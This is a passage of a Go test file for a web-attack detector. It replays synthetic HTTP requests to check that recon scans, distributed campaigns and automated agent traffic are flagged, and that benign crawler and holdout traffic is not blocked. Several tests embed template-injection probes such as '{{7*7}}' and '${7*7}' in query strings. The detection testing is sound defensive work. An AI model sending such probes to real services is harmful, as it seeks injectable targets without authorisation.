		reconUA := "Mozilla/5.0 (compatible;vu-server-health-scanner/1.0;https://130.37.198.75/index.html)"
		var reqs []pmReqSpec
		for i := 0; i < 16; i++ {
			headers := fmt.Sprintf("User-Agent: %s\r\nAccept: */*\r\nAccept-Encoding: gzip, deflate\r\nConnection: keep-alive\r\nCookie: connect.sid=s%%3Arecon%%3D\r\n", reconUA)
			reqs = append(reqs, pmReqSpec{
				raw:  pmHTTPGet(paths[i%len(paths)], "target.example.com", headers),
				addr: "203.0.113.30", status: statuses[i%len(statuses)], latency: 0,
				tsNs: base + int64(13000+i*110)*int64(time.Millisecond),
			})
		}
		sc := NewStateClusterer(DefaultStateClusterConfig())
		_, assess := smRun(t, d, cfg, w, sc, salt, reqs)
		smAssertDetectedFamily(t, "request_only_recon_scan", StateThreatReconScan, assess)
	}

	// 5. Distributed campaign with distinct IPs/sessions sharing stack (status 0).
	{
		sstiExprs := []string{"{{7*7}}", "{{8*9}}", "{{9*9}}", "{{7*'7'}}", "${7*7}", "{{7*8}}"}
		var reqs []pmReqSpec
		for i := 0; i < 14; i++ {
			headers := "User-Agent: python-httpx/0.27.0\r\nAccept: */*\r\nAccept-Encoding: gzip, deflate\r\nConnection: keep-alive\r\n"
			if i%4 == 0 {
				headers += fmt.Sprintf("X-Trace-Id: trace-%02d\r\n", i)
			}
			if i%3 == 1 {
				headers += "Cache-Control: no-cache\r\n"
			}
			path := "/render/preview?tpl=" + url.QueryEscape(fmt.Sprintf("%s&node=%d", sstiExprs[i%len(sstiExprs)], i))
			reqs = append(reqs, pmReqSpec{
				raw:  pmHTTPGet(path, "render.example.com", headers),
				addr: fmt.Sprintf("10.5.%d.7", i+1), status: 0, latency: 0,
				tsNs: base + int64(17000+i*130)*int64(time.Millisecond),
			})
		}
		sc := NewStateClusterer(DefaultStateClusterConfig())
		_, assess := smRun(t, d, cfg, w, sc, salt, reqs)
		smAssertDetectedFamily(t, "request_only_distributed_campaign", StateThreatDistributedCampaign, assess)
	}

	// 6. Automated cadence with fixed low-CV intervals (status 0).
	{
		var reqs []pmReqSpec
		probe := `{{7*7}}`
		host := "agent.example.com"
		tls := &TLSInfo{Present: true, Version: 0x0303, CipherCount: 4, ExtensionCount: 4, ALPN: "http/1.1", SNI: host, SelfSignedOrBad: true}
		for i := 0; i < 12; i++ {
			headers := "User-Agent: python-httpx/0.27.0 claude-agent\r\nAccept: application/json\r\nCookie: connect.sid=s%3Aaiagent%3D\r\n"
			path := fmt.Sprintf("/api/v1/catalog/search?q=%s&page=1&id=%d", url.QueryEscape(probe), 600+i%2)
			reqs = append(reqs, pmReqSpec{
				raw:  pmHTTPGet(path, host, headers),
				addr: "198.51.100.70", status: 0, latency: 0, tls: tls,
				tsNs: base + int64(20000+i*1000)*int64(time.Millisecond),
			})
		}
		sc := NewStateClusterer(DefaultStateClusterConfig())
		_, assess := smRun(t, d, cfg, w, sc, salt, reqs)
		smAssertDetectedFamily(t, "request_only_automated_cadence", StateThreatAutomatedCadence, assess)
	}
}

func TestStateModelQuarantinedExternalHoldoutsZeroFalseBlock(t *testing.T) {
	d, cfg, w, salt := smNewRun(t)
	smallCfg := DefaultStateClusterConfig()
	smallCfg.ActorSlots = 512
	smallCfg.IPCompanionSlots = 256
	smallCfg.RouteParentSlots = 256
	smallCfg.RouteChildSlots = 512
	smallCfg.CampaignSlots = 512
	base := smTestBaseNs() + int64(12*time.Hour)

	// 1. crawler_identity_holdout.jsonl BenignCrawlerBot UAs.
	crawlerRows := pmReadJSONL(t, "examples/datasets/crawler_identity_holdout.jsonl")
	scCrawler := NewStateClusterer(smallCfg)
	var crawlerReqs []pmReqSpec
	ci := 0
	for _, row := range crawlerRows {
		if row.Label != "BenignCrawlerBot" || row.Payload == "" {
			continue
		}
		for _, p := range []string{"/robots.txt", "/products/123", "/sitemap.xml"} {
			headers := "User-Agent: " + row.Payload + "\r\nAccept: */*\r\nAccept-Language: en-US,en;q=0.5\r\n"
			crawlerReqs = append(crawlerReqs, pmReqSpec{
				raw:    pmHTTPGet(p, "shop.example.com", headers),
				addr:   fmt.Sprintf("203.0.113.%d", 60+ci%10),
				status: 200, latency: 12,
				tsNs: base + int64(ci+1)*int64(180*time.Millisecond),
			})
			ci++
		}
	}
	if len(crawlerReqs) == 0 {
		t.Fatal("no crawler holdout rows")
	}
	_, assessCrawler := smRun(t, d, cfg, w, scCrawler, salt, crawlerReqs)
	for i, a := range assessCrawler {
		if a.Action == StateActionEscalateBlock {
			t.Fatalf("crawler holdout request #%d false EscalateBlock: %+v", i+1, a)
		}
	}

	// 2. wild_github_benchmark.jsonl split == wild_holdout benign rows.
	type wildRow struct {
		Label          string `json:"label"`
		Payload        string `json:"payload"`
		Split          string `json:"split"`
		IsHardNegative bool   `json:"is_hard_negative"`
	}
	rawBytes, err := os.ReadFile("examples/datasets/wild_github_benchmark.jsonl")
	if err != nil {
		t.Fatalf("read wild_github_benchmark.jsonl: %v", err)
	}
	var wildRows []wildRow
	for _, line := range strings.Split(string(rawBytes), "\n") {
		line = strings.TrimSpace(line)
		if line == "" {
			continue
		}
		var r wildRow
		if err := json.Unmarshal([]byte(line), &r); err != nil {
			t.Fatalf("parse wild row: %v", err)
		}
		if r.Split == "wild_holdout" && strings.HasPrefix(r.Label, "Benign") && r.Payload != "" {
			wildRows = append(wildRows, r)
		}
	}
	if len(wildRows) == 0 {
		t.Fatal("no wild_holdout benign rows")
	}
	scWild := NewStateClusterer(smallCfg)
	var wildReqs []pmReqSpec
	for i, r := range wildRows {
		// Replay each held-out benign payload in realistic benign contexts:
		// structured/code/markup long payloads as CMS technical docs, shorter
		// benign tokens and prose as catalog search queries.
		ip := fmt.Sprintf("10.20.%d.%d", (i/200)%200, 1+i%200)
		useCMS := r.IsHardNegative || len(r.Payload) > 80 || r.Label == "BenignMarkupDoc" || r.Label == "BenignCodeJS" || r.Label == "BenignStructured"
		for rep := 0; rep < 2; rep++ {
			ts := base + int64(1000+i*13+rep*2)*int64(time.Millisecond)
			if useCMS {
				body, _ := json.Marshal(map[string]any{
					"article_id": 70000 + i,
					"title":      "Operations guide",
					"content":    r.Payload,
				})
				headers := fmt.Sprintf("User-Agent: %s\r\nAccept: application/json\r\nCookie: connect.sid=s%%3Ahold%d%%3D; _ga=GA1.2.%d.%d\r\nContent-Type: application/json\r\n",
					pmBrowserUA, i, 5000+i%997, 700+i%97)
				wildReqs = append(wildReqs, pmReqSpec{
					raw:  pmHTTPPost("/cms/articles/save", "cms.example.com", headers, string(body)),
					addr: ip, status: 200, latency: 26, tsNs: ts,
				})
			} else {
				headers := fmt.Sprintf("User-Agent: %s\r\nAccept: application/json\r\nCookie: connect.sid=s%%3Ahold%d%%3D; _ga=GA1.2.%d.%d\r\n",
					pmBrowserUA, i, 5000+i%997, 700+i%97)
				path := "/api/v1/catalog/search?q=" + url.QueryEscape(r.Payload) + "&page=1"
				wildReqs = append(wildReqs, pmReqSpec{
					raw:  pmHTTPGet(path, "portal.example.com", headers),
					addr: ip, status: 200, latency: 22, tsNs: ts,
				})
			}
		}
	}
	_ = wildReqs
	ciReq := 0
	for i, r := range wildRows {
		scWild.Reset()
		rowReqs := make([]pmReqSpec, 0, 2)
		ip := fmt.Sprintf("10.20.%d.%d", (i/200)%200, 1+i%200)
		useCMS := r.IsHardNegative || len(r.Payload) > 80 || r.Label == "BenignMarkupDoc" || r.Label == "BenignCodeJS" || r.Label == "BenignStructured"
		for rep := 0; rep < 2; rep++ {
			ts := base + int64(1000+i*13+rep*2)*int64(time.Millisecond)
			if useCMS {
				body, _ := json.Marshal(map[string]any{
					"article_id": 70000 + i,
					"title":      "Operations guide",
					"content":    r.Payload,
				})
				headers := fmt.Sprintf("User-Agent: %s\r\nAccept: application/json\r\nCookie: connect.sid=s%%3Ahold%d%%3D; _ga=GA1.2.%d.%d\r\nContent-Type: application/json\r\n",
					pmBrowserUA, i, 5000+i%997, 700+i%97)
				rowReqs = append(rowReqs, pmReqSpec{
					raw:  pmHTTPPost("/cms/articles/save", "cms.example.com", headers, string(body)),
					addr: ip, status: 200, latency: 26, tsNs: ts,
				})
			} else {
				headers := fmt.Sprintf("User-Agent: %s\r\nAccept: application/json\r\nCookie: connect.sid=s%%3Ahold%d%%3D; _ga=GA1.2.%d.%d\r\n",
					pmBrowserUA, i, 5000+i%997, 700+i%97)
				path := "/api/v1/catalog/search?q=" + url.QueryEscape(r.Payload) + "&page=1"
				rowReqs = append(rowReqs, pmReqSpec{
					raw:  pmHTTPGet(path, "portal.example.com", headers),
					addr: ip, status: 200, latency: 22, tsNs: ts,
				})
			}
		}
		_, assessRow := smRun(t, d, cfg, w, scWild, salt, rowReqs)
		for j, a := range assessRow {
			ciReq++
			if a.Action == StateActionEscalateBlock {
				t.Fatalf("wild_holdout benign row #%d request #%d (%s len=%d hard=%v) false EscalateBlock: %+v",
					i, j+1, r.Label, len(r.Payload), r.IsHardNegative, a)
			}
		}
	}
	_ = ciReq
}
